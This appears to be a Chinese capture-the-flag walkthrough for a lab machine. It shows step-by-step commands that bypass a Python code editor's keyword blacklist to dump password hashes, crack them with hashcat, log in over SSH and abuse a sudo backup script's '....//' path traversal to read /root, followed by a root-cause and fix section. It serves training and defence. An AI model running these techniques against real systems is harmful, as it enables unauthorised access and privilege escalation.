# 夜班守则 题解

本题从初始靶机开始，目标是从公开的 Python Code Editor 发现应用执行边界问题，取得 martin 的 SSH 访问权限，再利用 sudo 授权的 Backy 备份程序读取 Root Flag。没有预置本地用户会话。

## 端口扫描与服务识别

启动靶机后，在攻击沙箱中设置本次实例的私网 IP，并扫描 TCP 端口：

~~~bash
$ read -r -p 'Target IP: ' TARGET_IP
$ nmap -sC -sV -p- "$TARGET_IP"
~~~

当前镜像对外提供的服务：

~~~text
22/tcp    open  ssh
5000/tcp  open  http
~~~

先访问 Python Code Editor：

~~~bash
$ curl -i "http://$TARGET_IP:5000/"
$ curl -i "http://$TARGET_IP:5000/about"
~~~

首页提供在线 Python 编辑器。点击 Run 后，浏览器将代码以表单方式 POST 到 /run_code，服务器返回 JSON，其中 output 字段包含执行结果。本题不需要先注册账户；公开编辑器即可运行代码。

## 确认代码执行与关键字过滤

先提交一段普通 Python 代码，确认编辑器会执行代码并返回标准输出：

~~~bash
$ curl -sS -X POST \
  --data-urlencode 'code=print(2+3)' \
  "http://$TARGET_IP:5000/run_code" | jq -r '.output'
5
~~~

再提交一个包含受限关键字的例子：

~~~bash
$ curl -sS -X POST \
  --data-urlencode 'code=import os' \
  "http://$TARGET_IP:5000/run_code" | jq -r '.output'
Use of restricted keywords is not allowed.
~~~

应用并没有建立独立的 Python Sandbox。它先对用户提交的源代码进行字符串黑名单检查，再通过 Python exec 执行代码。当前黑名单包含 import、open、os、subprocess、system、eval、exec 和 __builtins__ 等字符串。过滤的是提交文本，不是 Python 最终访问的对象或函数。

## 从在线编辑器读取账户记录

同一个 Flask 执行环境还保留了 SQLAlchemy 的 User 模型。它可以通过模块全局对象访问。当前实现的黑名单不限制 User、query 或 password，因此无需先取得交互式 Shell，就可以通过编辑器读取数据库记录。

在攻击沙箱中创建查询代码：

~~~bash
$ cat > /tmp/code-users.py <<'PY'
for user in User.query.all():
    print(user.username + ':' + user.password)
PY
~~~

通过相同的 POST /run_code 接口提交：

~~~bash
$ curl -sS -X POST \
  --data-urlencode code@/tmp/code-users.py \
  "http://$TARGET_IP:5000/run_code" | jq -r '.output'
development:759b74ce43947f5f4c91aeddc3e5bad3
martin:3de6f30c4a09c27fc71932bfc68474be
~~~

输出中的 martin 记录包含一个 32 位十六进制摘要。检查当前应用注册逻辑可以确认，密码使用无盐 MD5 计算后存入 SQLite。MD5 不适合密码存储，也使离线字典匹配非常快。

## 离线恢复 martin 的密码

将 martin 的摘要保存到攻击沙箱：

~~~bash
$ printf '%s\n' '3de6f30c4a09c27fc71932bfc68474be' > /tmp/martin.hash
~~~

使用常见密码字典进行 MD5 模式匹配：

~~~bash
$ hashcat -m 0 /tmp/martin.hash /usr/share/wordlists/rockyou.txt
~~~

匹配到的凭据为：

~~~text
3de6f30c4a09c27fc71932bfc68474be:nafeelswordsmaster
~~~

当前独立 E2E 使用有界候选词列表验证了相同的摘要与密码匹配；公开 Code Walkthrough 也记录了该密码的恢复结果。

## 通过 SSH 登录 martin

目标 SSH 服务监听 TCP 22。使用刚才恢复的凭据登录：

~~~bash
$ ssh martin@"$TARGET_IP"
martin@$TARGET_IP's password: nafeelswordsmaster

martin@code:~$ id -un
martin
~~~

现在获得的是目标主机上真实的 martin Linux 会话。后续 sudo、文件和 Backy 操作都在这个 SSH 会话中执行。

## 枚举 sudo 授权与 Backy 配置

先查看当前账户允许执行的管理命令：

~~~bash
martin@code:~$ sudo -l
...
(root) NOPASSWD: /usr/bin/backy.sh
...
~~~

martin 可以免密以 root 身份执行 /usr/bin/backy.sh。检查包装脚本：

~~~bash
martin@code:~$ sed -n '1,120p' /usr/bin/backy.sh
~~~

其中与路径检查有关的逻辑是：

~~~bash
updated_json=$(/usr/bin/jq '.directories_to_archive |= map(gsub("\\.\\./"; ""))' "$json_file")
echo "$updated_json" > "$json_file"

directories_to_archive=$(echo "$updated_json" | /usr/bin/jq -r '.directories_to_archive[]')
allowed_paths=("/var/" "/home/")
...
if [[ "$dir" == "$prefix"* ]]; then
~~~

脚本先用 jq 删除 ../，随后仅检查字符串是否以 /var/ 或 /home/ 开头。它没有对处理后的路径执行规范化，也没有确认规范化后的真实目录仍位于允许目录之下。

可以先在当前会话中验证 jq 的替换行为：

~~~bash
martin@code:~$ printf '%s\n' '{"directories_to_archive":["/var/....//root"]}' | jq '.directories_to_archive |= map(gsub("\\.\\./"; ""))'
{
  "directories_to_archive": [
    "/var/../root"
  ]
}
~~~

输入中的 ....// 经过一次 ../ 删除后仍留下 ../。处理后的字符串仍以 /var/ 开头，能够通过前缀检查；但文件系统解析 /var/../root 时，实际访问的是 /root。

## 创建备份任务并读取 Root Flag

在 martin 的家目录下创建任务文件和归档输出目录。不要把任务文件放在 /tmp 或 /dev/shm：当前包装脚本会在 sudo 上下文中原位重写 JSON，放在普通用户拥有的家目录可避免 sticky 临时目录的 protected_regular 写入限制。

~~~bash
martin@code:~$ mkdir -p /home/martin/backups/root-export
martin@code:~$ cat > /home/martin/backups/root-task.json <<'JSON'
{
  "destination": "/home/martin/backups/root-export",
  "archiving_cycle": "hourly",
  "multiprocessing": false,
  "verbose_log": false,
  "directories_to_sync": [],
  "directories_to_archive": [
    "/var/....//root"
  ],
  "exclude": []
}
JSON
~~~

使用 sudo 包装程序执行真实的 Go Backy 备份工具：

~~~bash
martin@code:~$ sudo -n /usr/bin/backy.sh /home/martin/backups/root-task.json
~~~

确认归档文件已生成：

~~~bash
martin@code:~$ find /home/martin/backups/root-export -maxdepth 1 -type f -name '*.tar.bz2' -print
/home/martin/backups/root-export/<generated-archive>.tar.bz2
~~~

归档中包含 /root 目录。使用 Python 标准库读取归档中路径以 root/root.txt 结尾的成员。将 <generated-archive>.tar.bz2 替换为上一条命令实际列出的文件名：

~~~bash
martin@code:~$ python3 - /home/martin/backups/root-export/<generated-archive>.tar.bz2 <<'PY'
import sys
import tarfile

with tarfile.open(sys.argv[1], "r:bz2") as archive:
    matches = [
        item for item in archive.getmembers()
        if item.isfile() and item.name.lstrip("/").endswith("root/root.txt")
    ]
    if len(matches) != 1:
        raise SystemExit("Expected exactly one root/root.txt in the archive")
    print(archive.extractfile(matches[0]).read().decode().strip())
PY
TTP{...}
~~~

TTP{...} 是占位符。提交当前实例实际返回的完整 Root Flag，即完成本题。整个过程读取的是 sudo Backy 生成的真实归档，不是直接读取容器挂载文件，也不需要把目标账户切换为 root。

## 漏洞原因与修复

Web 层的问题是把源代码字符串黑名单当成 Python Sandbox，但实际执行仍共享应用模块的全局对象。修复应采用真正的进程/容器隔离，不应在 Flask Worker 内执行不可信代码。

Root 阶段的问题是 Backy 包装脚本只做一次字符串替换，再用原始字符串前缀判断路径。正确做法应先规范化路径，再基于规范化后的真实路径执行目录边界检查；更好的方案是使用固定备份目标列表，而不是允许用户提交任意路径。

## 参考资料

- dua2z3rr，**Code Walkthrough - HTB Easy | Python Jail Bypass & Backup Script Path Traversal**（2025-08-05 发布，2026-09-01 更新）：https://dua2z3rr.github.io/posts/Code-Walkthrough/
- 0xdf，**HTB: Code**（2025-08-02）：https://0xdf.gitlab.io/2025/08/02/htb-code.html
- [Backy 上游源码](https://github.com/vdbsh/backy)，当前靶机固定版本为 1.2。
